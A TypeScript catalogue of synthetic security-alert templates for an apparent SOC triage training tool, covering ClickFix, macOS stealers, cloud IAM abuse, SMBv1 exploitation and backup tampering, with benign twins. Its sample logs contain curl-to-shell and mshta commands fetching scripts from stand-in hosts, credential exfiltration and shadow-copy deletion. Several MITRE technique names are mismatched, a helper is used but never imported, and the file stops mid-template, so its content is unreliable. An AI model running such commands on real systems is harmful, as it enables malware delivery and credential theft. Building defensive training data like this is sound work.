// ============================================================
// v215 BATCH 1 (A5) — CATALOGUE: ENDPOINT/CLOUD + MNC/OT +
// CROSS-ESTATE BENIGN TWINS
//
// 23 templates: ClickFix T1204.004 (PowerShell / mshta / macOS
// Terminal), macOS infostealers (Keychain, unsigned DMG +
// AppleScript persistence), GCP SA key creation, public GCS bucket,
// audit logging disabled (T1685 under TA0112), IAM privesc; the MNC
// helpdesk MFA-reset social-engineering pattern; legacy/OT SMBv1
// exploitation, unpatched ERP/FT edge, backup-tamper ransomware
// precursor; plus cross-estate benign twins (purple-team canary,
// analytics S3 migration, travel VPN on the register, verified
// helpdesk reset, ticketed OT vendor window, scheduled backup sweep,
// authorised vuln scan) and one honest FP (health-check probe) —
// every benign twin carrying high/critical severity the way real
// queues do.
// ============================================================
import type { AlertTemplate, AlertContent } from './templates'
import type { ChainContext } from './ids'
import { rr, pick, logTs, enrichmentFor } from './catalogue-v601-helpers'

const eport = () => rr(40000, 65000)

interface MkOpts { tierBand: 'L1' | 'L2' | 'L3_BASIC' | 'L3_DEEP'; estates?: string[] }

function mk(
  key: string, type: string, source: string, severity: AlertContent['severity'], weight: number,
  gen: (ctx?: ChainContext) => AlertContent,
  opts: MkOpts,
): AlertTemplate {
  return { key, type, source, severity, weight, gen, tierBand: opts.tierBand, estates: opts.estates }
}

const CLICKFIX = ['startup', 'mnc']
const MACOS = ['startup', 'mnc']
const CLOUDY = ['startup', 'scaleup']

export const BATCH215_ENDPOINT_TEMPLATES: AlertTemplate[] = [
  // ---------------- ENDPOINT — CLICKFIX ----------------
  mk('clickfix-powershell', 'ClickFix', 'EDR', 'High', 3, (ctx) => {
    const victimUser = ctx?.user ?? pick(['navya', 'field.sales9', 'c.moreau'])
    const victimHost = ctx?.host ?? pick(['dev-mbp-11', 'hq-wks-3341', 'eng-laptop-205'])
    return {
    type: 'ClickFix', source: 'EDR', severity: 'High',
    title: pick(['Fake CAPTCHA page drove a PowerShell paste to the workstation', 'ClickFix: user pasted a "verification" command', 'Clipboard-hijack page led to encoded PowerShell', 'ClickFix lure executed on a workstation browser', 'Pasted "bot check" command spawned PowerShell']),
    description: `The user opened a "verify you are human" page; the site copied an encoded PowerShell command to the clipboard and instructed the user to paste it into the Run dialog. EDR caught powershell.exe spawning from the browser with -enc ${'SGVsbG8…'} and an outbound fetch in the same second.`,
    srcIP: '10.0.2.55', dstIP: '45.83.66.201', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: victimHost, username: victimUser,
    rawLog: `${logTs(-600)} edr proc parent=browser.exe child=powershell.exe cmd="-enc SGVsbG8…" user=${victimUser} host=${victimHost} origin="Run dialog paste"\n${logTs(-595)} edr net proc=powershell.exe dst=45[.]83[.]66[.]201:443 bytes=${rr(400, 9000)} ja3=a0e9f5b6c2\n${logTs(-900)} proxy url="captcha-verify[.]top/are-you-human" referer=forum-paste origin_clipboard=1`,
    mitreId: 'T1204.004', mitreName: 'User Execution: Malicious Image', mitreTactic: 'Execution',
    groundTruth: 'True Positive',
    triageGuide: `ClickFix is social engineering that USES the user's hands. The tell is the parent process: a browser spawning an encoded shell is never a legitimate app pattern. Check what the decoded command does (download? persistence?) before containing.`,
    why: `The clipboard bypasses email filters, web filters, and download inspection — the user pastes the payload themselves. The browser→shell parent chain is the fingerprint.`,
    actions: ['Isolate the workstation + kill the shell chain', 'Decode the command for the case file (what was stage 2?)', 'Block the lure domain + search proxy logs for other viewers', 'Push the ClickFix awareness note to the org'],
    enrichment: enrichmentFor('malicious'),
    }
  }, { tierBand: 'L1', estates: CLICKFIX }),
  mk('clickfix-mshta', 'ClickFix', 'EDR', 'High', 3, (ctx) => {
    const victimUser = ctx?.user ?? 'arjun'
    const victimHost = ctx?.host ?? 'sales-wks-02'
    return {
    type: 'ClickFix', source: 'EDR', severity: 'High',
    title: pick(['mshta fetched a remote HTA after a "player update" paste', 'ClickFix variant: mshta running remote scriptlet', 'Media-player lure led to mshta execution', 'Pasted command chain reached mshta', 'LOLBin mshta spawned after fake-codec prompt']),
    description: `A fake "video codec required" page instructed the user to paste an mshta command. mshta.exe fetched an HTA from updates-svc.example and executed it — a second-stage script dropped a scheduled task before EDR blocked the outbound call.`,
    srcIP: '10.0.2.55', dstIP: '91.219.238.7', srcPort: eport(), dstPort: 80, protocol: 'HTTP',
    hostname: victimHost, username: victimUser,
    rawLog: `${logTs(-900)} edr proc parent=browser.exe child=mshta.exe cmd="mshta http://updates-svc[.]example/x.hta" user=${victimUser}\n${logTs(-895)} edr persistence new_schtask="UpdateCheck" author=${victimUser} host=${victimHost}\n${logTs(-890)} edr net proc=mshta.exe dst=91[.]219[.]238[.]7:80 blocked=true stage2=download`,
    mitreId: 'T1204.004', mitreName: 'User Execution: Malicious Image', mitreTactic: 'Execution',
    groundTruth: 'True Positive',
    triageGuide: `Same lure, different LOLBin — mshta gives attackers a signed interpreter. The scheduled task IS the persistence; remove it or the infection returns after cleanup. Check the drop site hash before reimage decisions.`,
    why: `The tasking layer (mshta) is legitimate Microsoft-signed, so allowlists trust it. The lure page is the only "malware" the user ever touched.`,
    actions: ['Remove the scheduled task + kill mshta chains', 'Block the HTA host + hunt for other pastes of the same lure', 'Isolate the host pending stage-2 review (task ran before the block)', 'Preserve the HTA sample for the intel pipeline'],
    enrichment: enrichmentFor('malicious'),
    }
  }, { tierBand: 'L1', estates: CLICKFIX }),
  mk('clickfix-macos-terminal', 'ClickFix', 'EDR', 'High', 3, (ctx) => {
    const victimUser = ctx?.user ?? pick(['mei', 'founder1', 'l.novak'])
    const victimHost = ctx?.host ?? pick(['founder-mbp-01', 'dev-mbp-12'])
    return {
    type: 'ClickFix', source: 'EDR', severity: 'High',
    title: pick(['macOS ClickFix: Terminal paste from a "fix" page', 'Founder pasted a curl|sh chain from a web lure', 'ClickFix on macOS — clipboard payload executed', 'Copy-paste fix-it page dropped a .sh runner', 'Terminal-spawned fetch after a "manual fix" prompt']),
    description: `A "your download failed — run this to fix" page instructed the user to paste a curl|sh chain into Terminal. EDR on macOS caught the terminal spawning a curl to 104.248.12.66 followed by sh executing the download. The user believed they were fixing a broken file transfer.`,
    srcIP: '10.0.2.55', dstIP: '104.248.12.66', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: victimHost, username: victimUser,
    rawLog: `${logTs(-480)} edr proc parent=Terminal child=curl cmd="curl -fsSL https://fixdl[.]example/x.sh" user=${victimUser} host=${victimHost}\n${logTs(-475)} edr proc parent=sh child=x.sh exec=true signed=false\n${logTs(-960)} proxy url="fixdl[.]example/repair?session=${rr(10000, 99999)}" referer=download-failed lure=clipboard_copy`,
    mitreId: 'T1204.004', mitreName: 'User Execution: Malicious Image', mitreTactic: 'Execution',
    groundTruth: 'True Positive',
    triageGuide: `macOS ClickFix works because Terminal is a sanctioned tool. Confirm the chain (browser → Terminal → curl → sh), get the script hash, then check persistence vectors macOS attackers favor: LaunchAgents and browser profiles.`,
    why: `Paste-to-Terminal bypasses Gatekeeper: no unsigned DMG, no quarantine attribute — just an executed script. The lure page is the whole infection chain.`,
    actions: ['Kill the shell chain + isolate the laptop', 'Pull the script: hash it, read the persistence section', 'Check LaunchAgents + browser cookie stores for follow-on', 'Block the lure domain org-wide'],
    enrichment: enrichmentFor('malicious'),
    }
  }, { tierBand: 'L1', estates: MACOS }),
  mk('macos-keychain-stealer', 'Infostealer', 'EDR', 'Critical', 3, (ctx) => {
    const victimUser = ctx?.user ?? 'mei'
    const victimHost = ctx?.host ?? 'dev-mbp-11'
    return {
    type: 'Infostealer', source: 'EDR', severity: 'Critical',
    title: pick(['Keychain dump + browser cookie theft on a Mac', 'macOS infostealer reading the Keychain and Chrome store', 'Credential harvest: security dump via unsigned binary', 'Stealer fingerprint: Keychain + cookies + notes', 'Mass credential exfil from a developer laptop']),
    description: `An unsigned binary executed on ${victimHost} and read /Users/${victimUser}/Library/Keychain + Chrome's cookie store + SSH keys in one 12-second burst, then POSTed a ${rr(2, 40)}MB archive to a file-share host. EDR blocked the POST at the network layer; the reads completed.`,
    srcIP: '10.0.2.55', dstIP: '45.155.205.99', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: victimHost, username: victimUser,
    rawLog: `${logTs(-300)} edr proc name=updatehelper signed=false path=/tmp/.updt user=${victimUser} reads=keychain,chrome_cookies,ssh_keys duration=12s\n${logTs(-290)} edr file access target="~/Library/Keychain/*" proc=updatehelper count=${rr(200, 900)}\n${logTs(-285)} proxy connect src=${victimHost} dst=file-bin[.]example bytes_out=${rr(2, 40)}MB blocked_at=egress archive=zip`,
    mitreId: 'T1555.001', mitreName: 'Credentials from Password Stores: Credentials from Web Browsers', mitreTactic: 'Credential Access',
    groundTruth: 'True Positive',
    triageGuide: `Stealer math: reads completed + egress blocked = credentials MIGHT be safe, but the local reads still exposed them to the process. Assume compromise: rotate every token the laptop held (SSH keys, browser sessions, git credentials). Check the binary's delivery path (how did updatehelper land?)`,
    why: `Modern macOS stealers skip Keychain prompts by reading what they can and grabbing browser stores outright — those hold session cookies that never needed a password. The 12-second burst is the standard stealer clock.`,
    actions: ['Isolate the laptop + hunt updatehelper fleet-wide', 'Rotate SSH keys + revoke browser sessions + rotate git tokens', 'Recover the binary sample + hash it for intel', 'Verify the blocked egress: check for a second-stage retry channel'],
    enrichment: enrichmentFor('malicious'),
    }
  }, { tierBand: 'L2', estates: MACOS }),
  mk('macos-unsigned-dmg-applescript', 'Persistence', 'EDR', 'High', 3, (ctx) => {
    const victimUser = ctx?.user ?? pick(['tomasz', 'j.park'])
    const victimHost = ctx?.host ?? pick(['dev-mbp-12', 'eng-laptop-205'])
    return {
    type: 'Persistence', source: 'EDR', severity: 'High',
    title: pick(['Unsigned DMG dropped a LaunchAgent + AppleScript persistence', 'macOS persistence: user LaunchAgent from an unsigned install', 'AppleScript-based persistence next to a rogue LaunchAgent', 'New login item executing an AppleScript runner', 'Unsigned installer established boot persistence']),
    description: `An unsigned DMG ("EmployeeHandbook.dmg", downloaded from a file-share host) installed ~/Library/LaunchAgents/com.employee.update.plist pointing to an AppleScript runner. EDR flagged the unsigned binary + the persistence path in one correlation. The runner wakes on login and "syncs" to an external host.`,
    srcIP: '10.0.2.55', dstIP: '185.156.73.54', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: victimHost, username: victimUser,
    rawLog: `${logTs(-7200)} edr file name=EmployeeHandbook.dmg signed=false size=${rr(40, 200)}MB source=file-share host history=downloaded\n${logTs(-7180)} edr persistence new_launchagent=com.employee.update.plist user=${victimUser} exec=osascript runner=${'~/Library/Application Support/.sync.scpt'}\n${logTs(-7150)} edr proc parent=launchd child=osascript script=.sync.scpt net=sync_external`,
    mitreId: 'T1547.011', mitreName: 'Registry Run Keys / Startup Folder: Port Monitors', mitreTactic: 'Persistence',
    groundTruth: 'True Positive',
    triageGuide: `DMG → LaunchAgent → AppleScript is the macOS persistence triad. The plist IS the persistence decision; the AppleScript hides from bash-history-style audits. Get the sync host from the script before it changes.`,
    why: `Boot-time execution on macOS lives in LaunchAgents — attackers know defenders read bash history more than plist files. The unsigned chain (DMG→agent→script) makes the whole thing provably non-Apple.`,
    actions: ['Remove the LaunchAgent + kill the osascript chain', 'Isolate the laptop + block the sync host', 'Check other LaunchAgents for the same com.* prefix family', "Determine the DMG delivery path (mail? chat? browser?)"],
    enrichment: enrichmentFor('malicious'),
    }
  }, { tierBand: 'L2', estates: MACOS }),

  // ---------------- CLOUD ----------------
  mk('gcp-sa-key-creation', 'Cloud Key Abuse', 'CloudTrail', 'High', 3, () => {
    return {
    type: 'Cloud Key Abuse', source: 'CloudTrail', severity: 'High',
    title: pick(['Service-account key created for a high-privilege SA', 'New SA key on the billing owner outside the rotation window', 'Long-lived key minted for a service account', 'SA key creation flood on a sensitive account', 'Key mint for the data-pipeline SA at 03:00']),
    description: `${rr(1, 5)} JSON key(s) created for the ${pick(['billing-owner@', 'data-pipeline@', 'deploy@'])} service account — the account holds editor + secrets-reader roles. No rotation window or ticket covers the creation, and the minting session came from a workstation IP, not the CI subnet.`,
    srcIP: '10.0.2.55', dstIP: '10.0.1.22', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'gcp-runner-01', username: pick(['ops.hana', 'dev.rohit', 'ml.ops1']),
    rawLog: `${logTs(-2700)} cloudtrail event=CreateAccessKey service_account=data-pipeline@src ${'src=' + '10.0.2.55'} session_workstation=true roles=editor,secretsReader rotation_due=false\n${logTs(-2680)} cloudtrail event=ServiceAccountKeyCreated key_type=json age_s=0 by=user session_ip=10.0.2.55 ticket_ref=none`,
    mitreId: 'T1098.001', mitreName: 'Account Manipulation: Additional Cloud Credentials', mitreTactic: 'Persistence',
    groundTruth: 'True Positive',
    triageGuide: `Long-lived keys are the persistence primitive of cloud attacks. Verify: does a rotation schedule exist (no), is the minting source the CI lane (workstation), and did the key get USED yet? The use search decides severity.`,
    why: `A minted key survives password resets, session revocations and MFA — it is a permanent side door. The ticketless workstation mint is the fingerprint of hands-on-keyboard or a leaked credential.`,
    actions: ['Disable the new key immediately (reversible)', 'Search for authentications with this key across the org', 'Enforce key-age policy + alert on creation for Tier-0 roles', 'Rotate the SA to Workload Identity (keys never mint)'],
    enrichment: enrichmentFor('clean'),
    }
  }, { tierBand: 'L2', estates: CLOUDY }),
  mk('public-gcs-bucket-pii', 'Data Exposure', 'CSPM', 'Critical', 3, () => {
    return {
    type: 'Data Exposure', source: 'CSPM', severity: 'Critical',
    title: pick(['Customer PII in a public GCS bucket', 'Storage bucket public for 6 days with PII inside', 'allUsers permission on the document store', 'Public bucket containing scanned IDs', 'CSPM: PII bucket reachable without auth']),
    description: `The customer-documents bucket (${pick(['custdocs-2026', 'onboarding-scan', 'kyc-uploads'])}) is public (allUsers: objectViewer) for ${rr(4, 9)} days and contains ${rr(1200, 40000)} objects: scanned IDs, proofs of address, PII. The CSPM scan surfaced the drift ${rr(30, 300)} minutes after an IAM change; access logs show ${rr(2, 40)} external downloads already.`,
    srcIP: '10.0.1.22', dstIP: '10.0.2.10', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'gcp-runner-01', username: 'svc_gcs_backup',
    rawLog: `${logTs(-7200)} cspm finding=public_bucket bucket=custdocs-2026 principal=allUsers age_days=${rr(4, 9)} objects=${rr(1200, 40000)} class=PII\n${logTs(-3600)} storage event=object.get bucket=custdocs-2026 src=${pick(['104.248.12.66', '185.220.101.34'])} external=true count=${rr(2, 40)}\n${logTs(-90000)} cloudtrail event=SetIamPolicy bucket=custdocs-2026 delta=+allUsers by=svc_gcs_backup ticket_ref=none`,
    mitreId: 'T1530', mitreName: 'Data from Cloud Storage', mitreTactic: 'Collection',
    groundTruth: 'True Positive',
    triageGuide: `Public PII with external reads is a reportable breach clock, not a posture note. Get the external download list (who, how many, what objects), the IAM-change trail (who made it public + why), then engage the disclosure process.`,
    why: `One IAM delta turns posture into incident. The external object.get events are the proof of access that turns "exposed" into "accessed".`,
    actions: ['Remove allUsers from the bucket policy NOW', 'Freeze object versioning to preserve evidence', 'Enumerate external reads for the disclosure assessment', 'Root-cause the IAM change (why did svc_gcs_backup touch it?)'],
    enrichment: enrichmentFor('malicious'),
    }
  }, { tierBand: 'L1', estates: CLOUDY }),
  mk('cloud-audit-disabled', 'Defense Impairment', 'CloudTrail', 'High', 3, () => {
    return {
    type: 'Defense Impairment', source: 'CloudTrail', severity: 'High',
    title: pick(['Audit logging silently disabled in the org', 'Cloud audit trail turned off by a service principal', 'Sink deleted on the audit pipeline', 'Logging disabled during a security review', 'Audit-log ingestion gap of 40 minutes']),
    description: `The org-level audit sink was deleted at ${pick(['02:14', '23:47'])} by svc_featureflag (a principal that never touches logging), creating a ${rr(20, 90)}-minute telemetry gap before a canary alarm re-enabled it. Inside the gap: ${rr(3, 12)} privileged IAM actions with no audit records.`,
    srcIP: '10.0.3.100', dstIP: '10.0.1.22', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'k8s-node-a7', username: 'svc_featureflag',
    rawLog: `${logTs(-7200)} cloudtrail event=DeleteSink target=org-audit by=svc_featureflag note="principal has no logging-history" ticket_ref=none\n${logTs(-4560)} cloudtrail event=SetIamPolicy gap_window=true actions=${rr(3, 12)} audit_record=absent\n${logTs(-3000)} alerting canary=re_enable_logging recovered=true gap_minutes=${rr(20, 90)}`,
    mitreId: 'T1685', mitreName: 'Impair Defenses', mitreTactic: 'Defense Impairment',
    groundTruth: 'True Positive',
    triageGuide: `Defense impairment is the prelude, not the crime — the question is what happened INSIDE the gap. Reconstruct the ${rr(3, 12)} IAM actions from downstream drift (what changed that nobody changed on purpose), and ask why svc_featureflag held sink-delete rights at all.`,
    why: `Turning off the audit trail is the cloud equivalent of disabling the camera before the robbery. The sink-delete by a non-logging principal is the tell that survives its own gap.`,
    actions: ['Reconstruct gap-window actions via config-drift diff', 'Remove sink-delete from every non-logging principal', 'Add the canary re-enable + page-on-disable control permanently', 'Treat the gap as hostile until the drift diff proves otherwise'],
    enrichment: enrichmentFor('malicious'),
    }
  }, { tierBand: 'L2', estates: CLOUDY }),
  mk('iam-privilege-escalation', 'Privilege Escalation', 'CloudTrail', 'Critical', 3, () => {
    return {
    type: 'Privilege Escalation', source: 'CloudTrail', severity: 'Critical',
    title: pick(['IAM privesc: own-permission grant on a user account', 'Self-granted admin via role binding', 'iam.serviceAccountAdmin taken by a human', 'Privilege escalation through custom-role edit', 'Editor role self-assigned, then keys minted']),
    description: `A human principal (${pick(['growth.kim', 'dev.rohit'])}) edited its own role binding: added iam.serviceAccountAdmin + editor in one update, then minted a key for the deploy SA within ${rr(3, 20)} minutes. No change ticket, no approval workflow hit — the self-service path bypassed both.`,
    srcIP: '10.0.2.55', dstIP: '10.0.1.22', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'gcp-runner-01', username: 'dev.rohit',
    rawLog: `${logTs(-3600)} cloudtrail event=UpdateIamPolicy self_grant=true principal=dev.rohit delta=+iam.serviceAccountAdmin,+editor approver=none ticket_ref=none\n${logTs(-3500)} cloudtrail event=ServiceAccountKeyCreated by=dev.rohit sa=deploy@ minutes_after_grant=${rr(3, 20)}`,
    mitreId: 'T1098', mitreName: 'Account Manipulation', mitreTactic: 'Privilege Escalation',
    groundTruth: 'True Positive',
    triageGuide: `The self-grant is the verdict: principals never edit their own role bindings in a healthy IAM design. Check whether the principal was already compromised (session origin, MFA state), then what the minted key did next.`,
    why: `Cloud privesc is one API call. The two-step (grant → mint key) is the standard escalation chain; the self-service grant with no approver is the control gap.`,
    actions: ['Revert the binding + revoke the minted key', "Kill the principal sessions + force re-auth", 'Diff every action the minted key performed', 'Enforce bindings via PR-only workflows (no self-service)'],
    enrichment: enrichmentFor('malicious'),
    }
  }, { tierBand: 'L2', estates: CLOUDY }),
  mk('ben-sccm-intune-powershell', 'Automation', 'EDR', 'High', 3, (ctx) => {
    const victimHost = ctx?.host ?? pick(['hq-wks-3341', 'branch-wks-88'])
    return {
    type: 'Automation', source: 'EDR', severity: 'High',
    title: pick(['Patch Tuesday PowerShell remoting from SCCM', 'SCCM wave pushing updates overnight', 'Intune management extension running scripts fleet-wide', 'Endpoint fleet PowerShell burst on the patch cadence', 'Management-plane script storm matching the monthly window']),
    description: `${rr(200, 2000)} PowerShell process spawns across the fleet between 02:00 and 04:00 — the monthly patch wave. Initiated by the SCCM client (signed, svc_sccm_push), script hashes match the approved catalogue, and the wave matches the published Patch Tuesday schedule.`,
    srcIP: '10.0.1.15', dstIP: '10.0.2.55', srcPort: eport(), dstPort: 5985, protocol: 'WINRM',
    hostname: victimHost, username: 'svc_sccm_push',
    rawLog: `${logTs(-14400)} edr fleet_powershell_spawns=${rr(200, 2000)} window=02:00-04:00 initiator=sccm_client signed=true svc=svc_sccm_push\n${logTs(-14380)} sccm event=patch_wave wave=monthly hosts=${rr(800, 20000)} schedule=patch_tuesday scripts_approved=true`,
    mitreId: 'T1059.001', mitreName: 'Command and Scripting Interpreter: PowerShell', mitreTactic: 'Execution',
    groundTruth: 'Benign True Positive',
    triageGuide: `A PowerShell storm at 02:00 is Patch Tuesday doing its job — verify the initiator (SCCM client, signed), the script catalogue match, and the published schedule. Any spawn OUTSIDE the approved script hashes is the hunt.`,
    why: `The loudest noise event in enterprise security is also the most benign. The three anchors (initiator, catalogue, schedule) are why L1s sleep through patch night.`,
    actions: ['Verify initiator + script catalogue + schedule (one query)', 'Diff spawns against the approved hashes for stragglers', 'Close as benign-true-positive citing the patch wave'],
    enrichment: enrichmentFor('clean'),
    }
  }, { tierBand: 'L1', estates: ['mnc', 'scaleup'] }),
  mk('ben-chaos-drill-terminated', 'Automation', 'CloudTrail', 'Medium', 3, () => {
    return {
    type: 'Automation', source: 'CloudTrail', severity: 'Medium',
    title: pick(['Chaos drill terminated production services on schedule', 'Fault-injection test matched the chaos calendar', 'Service kills from the chaos runner (approved)', 'SRE chaos drill fingerprint on the control plane', 'Resilience drill terminating instances as designed']),
    description: `The chaos runner terminated ${rr(2, 9)} services in the staging cell during the scheduled drill (calendar entry + drill tag on every action). The termination pattern matches the published experiment plan exactly, and every event carries the chaos-team's immutable tag.`,
    srcIP: '10.0.3.100', dstIP: '10.0.1.22', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'k8s-node-b2', username: 'sre.oncall',
    rawLog: `${logTs(-5400)} cloudtrail event=DeleteService tag=chaos-drill-${rr(2026, 2027)} calendar=scheduled by=chaos-runner cell=staging count=${rr(2, 9)}\n${logTs(-5390)} chaos event=experiment plan=published-${rr(1, 99)} actions_match=true blast_radius=staging_only`,
    mitreId: 'T1489', mitreName: 'Service Stop', mitreTactic: 'Impact',
    groundTruth: 'Benign True Positive',
    triageGuide: `Service termination is impact-mode severity — unless the chaos tag + calendar say otherwise. Verify the tag is immutable (tags CAN be spoofed; the calendar cross-check is the control), and confirm the blast radius is staging.`,
    why: `Chaos engineering deliberately produces the exact telemetry of an attack. The drill tag + calendar + blast radius is the only honest way to say "this is fine".`,
    actions: ['Verify drill tag + calendar + blast radius', 'Close as benign-true-positive citing the experiment plan', 'Log response-time metrics to the drill report for the readiness trend'],
    enrichment: enrichmentFor('clean'),
    }
  }, { tierBand: 'L1', estates: ['bigtech'] }),

  // ---------------- MNC ----------------
  mk('helpdesk-mfa-reset-social', 'Social Engineering', 'IAM', 'Critical', 3, (ctx) => {
    const victimUser = ctx?.user ?? pick(['exec.asst1', 'm.kowalski', 'l.rossi'])
    return {
    type: 'Social Engineering', source: 'IAM', severity: 'Critical',
    title: pick([`VIP MFA reset via helpdesk social engineering`, 'Helpdesk reset after a failed verification answer', 'MFA reset on a VIP account without callback verification', 'Social-engineered reset completed in the reset window', 'Helpdesk MFA bypass: caller passed only one of three checks']),
    description: `The helpdesk completed an MFA reset for ${victimUser} (executive lane) after a caller claiming travel-loss passed only the employee-ID check. The callback-verification step was skipped ("the exec was in a meeting"). Four minutes after the reset, a new MFA method enrolled from an external IP and the first session opened from a network never seen on this account.`,
    srcIP: '203.0.113.45', dstIP: '10.0.1.15', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'entra-sync-01', username: victimUser,
    rawLog: `${logTs(-3600)} itsm ticket=RESET-${rr(10000, 99999)} caller_verified=employee_id_only callback=skipped reason="travel, lost device" target=${victimUser} tier=vip\n${logTs(-3596)} idp event=mfa_reset by=helpdesk.t3 target=${victimUser} verified_factors=1_of_3\n${logIp(-3592, 'idp event=new_mfa_enrollment device=iPhone-15 external=true minutes_after_reset=4')}\n${logIp(-3580, 'idp event=signin user=' + victimUser + ' geo=never_seen_before new_device=true')}`,
    mitreId: 'T1078', mitreName: 'Valid Accounts', mitreTactic: 'Initial Access',
    groundTruth: 'True Positive',
    triageGuide: `The reset ticket IS the attack surface: one-of-three verification + skipped callback. The enrollment 4 minutes later from an external IP is the confirmation. Kill the new method first, then verify with the executive on a known-good channel.`,
    why: `Helpdesk resets are the MFA bypass that will never be patched — the human at the desk is the vulnerability. The enrollment-then-login sequence after a weak-verified reset is the canonical chain.`,
    actions: ['Revoke the new MFA method + kill all sessions for the account', 'Call the executive on the REGISTERED number (never the ticket number)', 'Pull the reset ticket + agent coaching record for the case file', 'Enforce mandatory callback for VIP resets — no exceptions, no meetings'],
    enrichment: enrichmentFor('malicious'),
    }
  }, { tierBand: 'L2', estates: ['mnc'] }),

  // ---------------- LEGACY / OT ----------------
  mk('smb1-exploit-entry', 'Exploitation', 'IDS/IPS', 'Critical', 3, (ctx) => {
    const victimHost = ctx?.host ?? pick(['erp-edge-01', 'file-eu-03', 'plant-wks-17'])
    return {
    type: 'Exploitation', source: 'IDS/IPS', severity: 'Critical',
    title: pick(['SMBv1 exploit pattern against the legacy file server', 'Eternal-family signature on the plant VLAN', 'SMBv1 exploitation attempt with a successful session', 'Legacy share service exploited from the DMZ', 'IDS: SMBv1 exploit + follow-on admin share access']),
    description: `The IDS matched an SMBv1 exploit signature (${pick(['MS17-010 family', 'EternalBlue variant'])}) from the DMZ against ${victimHost}, which still runs SMBv1 for a legacy application. The exploit signature was followed by an authenticated admin-share session from the same source within 8 seconds — the session succeeded.`,
    srcIP: '185.220.101.34', dstIP: '10.0.2.55', srcPort: eport(), dstPort: 445, protocol: 'SMB',
    hostname: victimHost, username: 'n/a',
    rawLog: `${logTs(-1800)} ids sig=ET EXPLOIT SMBv1 target=${victimHost} port=445 src=185[.]220[.]101[.]34 verdict=alert\n${logIp(-1792, 'smb session=setup target=\\\\\\' + victimHost + '\\\\ipc$ auth=success src=185[.]220[.]101[.]34 admin_share=true')}\n${logIp(-1780, 'smb file=\\\\\\\\' + victimHost + '\\\\c$\\windows\\temp op=write result=success')}`,
    mitreId: 'T1210', mitreName: 'Exploitation of Remote Services', mitreTactic: 'Lateral Movement',
    groundTruth: 'True Positive',
    triageGuide: `Exploit signature + successful session + admin-share write is the full chain — treat the host as compromised. Confirm SMBv1 is actually enabled (it must be, or the exploit failed), then isolate the segment, not just the host.`,
    why: `Legacy estates run the same exploits the internet ran in 2017. SMBv1 on a file server behind a flat VLAN is a single-packet takeover with follow-on C2 writes.`,
    actions: ['Isolate the host + the plant VLAN segment (OT sign-off first)', 'Pull the written file (hash + sandbox) before cleanup', 'Disable SMBv1 if the legacy app allows (change window)', 'Hunt the DMZ→plant path for how the source reached 445'],
    enrichment: enrichmentFor('malicious'),
    }
  }, { tierBand: 'L2', estates: ['legacy_ot'] }),
  mk('erp-edge-exploit-attempt', 'Exploitation', 'WAF', 'High', 3, () => {
    return {
    type: 'Exploitation', source: 'WAF', severity: 'High',
    title: pick(['Unpatched file-transfer appliance exploit attempts', 'Known CVE chain probed on the ERP edge', 'File-transfer service hit with the advisory exploit', 'WAF: exploit payloads against the legacy ERP portal', 'Pre-auth file-share exploit attempts from 3 ASNs']),
    description: `${rr(40, 400)} exploit attempts against the unpatched file-transfer appliance (public advisory CVE-2024-${rr(10000, 99999)}, exploited in the wild) from ${rr(3, 9)} ASNs in the last hour. The WAF blocked ${rr(95, 99)}%; the ${rr(1, 5)} that got through failed the appliance's second auth layer — so far.`,
    srcIP: '91.219.238.7', dstIP: '192.0.2.77', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'ft-server-01', username: 'n/a',
    rawLog: `${logTs(-3600)} waf attempts=${rr(40, 400)} target=ft-server-01 cve=CVE-2024-${rr(10000, 99999)} blocked_pct=${rr(95, 99)} sources=${rr(3, 9)}_asns\n${logIp(-3000, 'ft log path=/guest/upload payload=exploit_chain auth_layer_2=reject passed_waf=true count=' + rr(1, 5))}\n${logIp(-5400, 'asset inventory host=ft-server-01 patch_level=behind advisory CVE-2024-' + rr(10000, 99999) + ' risk=KEV-listed')}`,
    mitreId: 'T1190', mitreName: 'Exploit Public-Facing Application', mitreTactic: 'Initial Access',
    groundTruth: 'True Positive',
    triageGuide: `Attempts + a KEV-listed unpatched appliance = a countdown. The ${rr(1, 5)} WAF-pass-throughs failed auth today; the question is whether the next variant does. The asset record (behind advisory) is the risk decision: patch or isolate NOW.`,
    why: `Unpatched edge appliances with public advisories get mass-exploited within days. The WAF's 99% is not a control; it is a statistic — the patch is the control.`,
    actions: ['Patch or isolate the appliance before the next wave (today)', 'Tighten the WAF rule set to block the payload family', 'Verify the auth-layer rejects were not partial successes', 'Schedule the appliance replacement if the vendor is EOL'],
    enrichment: enrichmentFor('malicious'),
    }
  }, { tierBand: 'L2', estates: ['legacy_ot'] }),
  mk('backup-tamper-precursor', 'Ransomware Precursor', 'EDR', 'Critical', 3, (ctx) => {
    const victimHost = ctx?.host ?? pick(['backup-srv-02', 'file-eu-03', 'hist-srv-01'])
    return {
    type: 'Ransomware Precursor', source: 'EDR', severity: 'Critical',
    title: pick(['Backup tampering: retention policy changed to 1 day', 'Shadow copies deleted before any encryption event', 'Backup agent credentials used to disable schedules', 'Ransomware precursor: backup deletion attempts', 'VSS wipe + retention change on the backup lane']),
    description: `The backup server's retention policy was changed from 30 days to 1 and ${rr(2, 20)} shadow-copy sets were deleted using the backup agent's own credentials — the classic pre-encryption preparation. No encryption has started yet; the tampering is the wave-before-the-wave, leaving a ${rr(20, 120)}-minute window.`,
    srcIP: '10.0.2.55', dstIP: '10.0.1.15', srcPort: eport(), dstPort: 445, protocol: 'SMB',
    hostname: victimHost, username: 'svc_backup',
    rawLog: `${logIp(-3600, 'backup event=policy_change field=retention from=30d to=1d by=svc_backup source=remote ticket_ref=none')}\n${logIp(-3590, 'vss event=shadow_copy_delete sets=' + rr(2, 20) + ' tool=vssadmin by=svc_backup host=' + victimHost)}\n${logIp(-3580, 'backup event=schedule_disable jobs=' + rr(2, 12) + ' by=svc_backup source=remote note="credentials valid, action unscheduled"')}`,
